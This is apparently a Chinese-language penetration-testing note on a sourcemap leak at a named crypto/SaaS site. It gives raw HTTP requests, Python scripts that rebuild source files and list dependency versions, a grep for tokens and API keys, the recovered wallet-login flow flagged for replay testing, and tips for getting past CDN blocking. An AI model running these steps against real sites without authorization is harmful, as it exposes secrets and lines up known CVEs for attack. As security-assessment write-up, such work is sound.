# 生产 SPA sourcemap 匿名下载 → 业务源码 + 依赖版本清单

## 前提
- webpack / Vue-CLI 构建的 SPA，生产包保留了 `//# sourceMappingURL=`，且 `.map` 未被 nginx/CDN 拦截。
- 匿名可达，无需 Cookie/Token/Referer。
- 本机走 HTTP 代理时注意 `--noproxy '*'`（或确认代理链不会返回代理页），否则假阴性。

## 请求（实测原文）
```
GET /js/app.3f0e159f.js.map HTTP/1.1
Host: app.equinoxlabs.ai
Referer: https://app.equinoxlabs.ai/
Accept-Encoding: gzip, deflate, br
```
```
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 248904

{"version":3,"file":"js/app.3f0e159f.js","sources":[...,"webpack://equinox/src/config/chain.js",...],"sourcesContent":[...]}
```
```
GET /js/chunk-vendors.b86555a9.js.map HTTP/1.1
Host: app.equinoxlabs.ai
Referer: https://app.equinoxlabs.ai/
```
```
HTTP/1.1 200 OK
Content-Length: 11207047        # sources 含 1250 个 node_modules 文件
```

## 解析脚本
```python
import json, os

def restore(mapfile, outdir):
    m = json.load(open(mapfile))
    src = m.get('sources') or []
    con = m.get('sourcesContent') or []
    print('%s: sources=%d content=%d' % (mapfile, len(src), len(con)))
    os.makedirs(outdir, exist_ok=True)
    n = 0
    for i, (p, c) in enumerate(zip(src, con)):
        if not c:
            continue
        rel = p.replace('webpack:///', '').replace('webpack://', '').lstrip('./').replace('..', '_')
        open(os.path.join(outdir, '%04d_%s' % (i, rel.replace('/', '_'))), 'w', encoding='utf-8').write(c)
        n += 1
    print('restored %d files' % n)

restore('app.js.map', 'restored_app')
restore('vendors.js.map', 'restored_vendors')
```

## 依赖版本清单（本条目新增价值点）
```python
import json, re, collections
m = json.load(open('vendors.js.map'))
pkgs = collections.Counter()
for p in (m.get('sources') or []):
    mm = re.search(r'node_modules/((?:@[^/]+/)?[^/]+)/', p)
    if mm:
        pkgs[mm.group(1)] += 1
for k, v in pkgs.most_common():
    print('%-45s %d files' % (k, v))
```
拿到包名后，在该包目录的源码里找版本串（`package.json`、`version` 常量、`.version` 赋值），得到**精确版本**，再与 CVE 影响区间比对。对交易所/SaaS 前端尤其有用：axios、ethers、vue-i18n、moment、lodash 这类依赖的已知问题可以直接落到版本上，而不是靠页面特征猜。

## 本次还原出的信息类型（可复用的 grep 目标）
```bash
grep -rniE 'api|/v[0-9]/|authorization|bearer|x-api|token|nonce|signMessage|login|contract|0x[0-9a-fA-F]{40}|projectId|wss?://' restored_app/ | head -100
```
- `src/config/chain.js`：BSC 合约地址（示例 `0xb81a…BD86`、`0x44E4…802d`、USDT `0x55d3…7955`）、WalletConnect projectId `<REDACTED>`。
- `src/components/Navbar.vue`：`get_nonce` → `signMessage` → `login` 的钱包签名登录流程，可据此构造登录态与重放测试。
- `src/main.js`：API base 与统一鉴权头，是后续接口枚举/越权测试的入口清单。
- `chunk-vendors.map`：1250 个 node_modules 文件 → axios@0.21.4、vue-i18n 8.28.2、ethers 6.16.0 等。

## 判据
1. bundle 末尾存在 `//# sourceMappingURL=xxx.js.map`。
2. `.map` 匿名返回 200，首字节 `{`，Content-Type 为 JSON/octet-stream（不是 SPA 兜底的 text/html）。
3. `sources` 与 `sourcesContent` 条数 1:1，能还原出真实 `.vue`/`.js` 文件。
4. 还原内容含线上不可见的业务信息（合约地址、签名流程、API base、依赖精确版本）即泄露成立。

## 定级建议
只读、无需认证、无直接越权 → 通常 **low**。它的真正价值是后续接口审计与 CVE 版本比对的**情报底座**，不要在这一步过度投入。

## 失败常见原因
- **404/403**：CDN 按扩展名拦 `.map`；试 `?`、`%3f`，或找源站 IP 用 Host 头直打绕过。
- **200 但 text/html**：SPA 兜底路由返回 index.html，假阳性，必须校验首字节。
- **sourcesContent 为空**：构建只保留 sources 路径，价值降级为目录结构与模块命名。
- **还原 0 个文件**：多段 map（`sections[]`），需递归解析 `sections[].map.sources/sourcesContent`。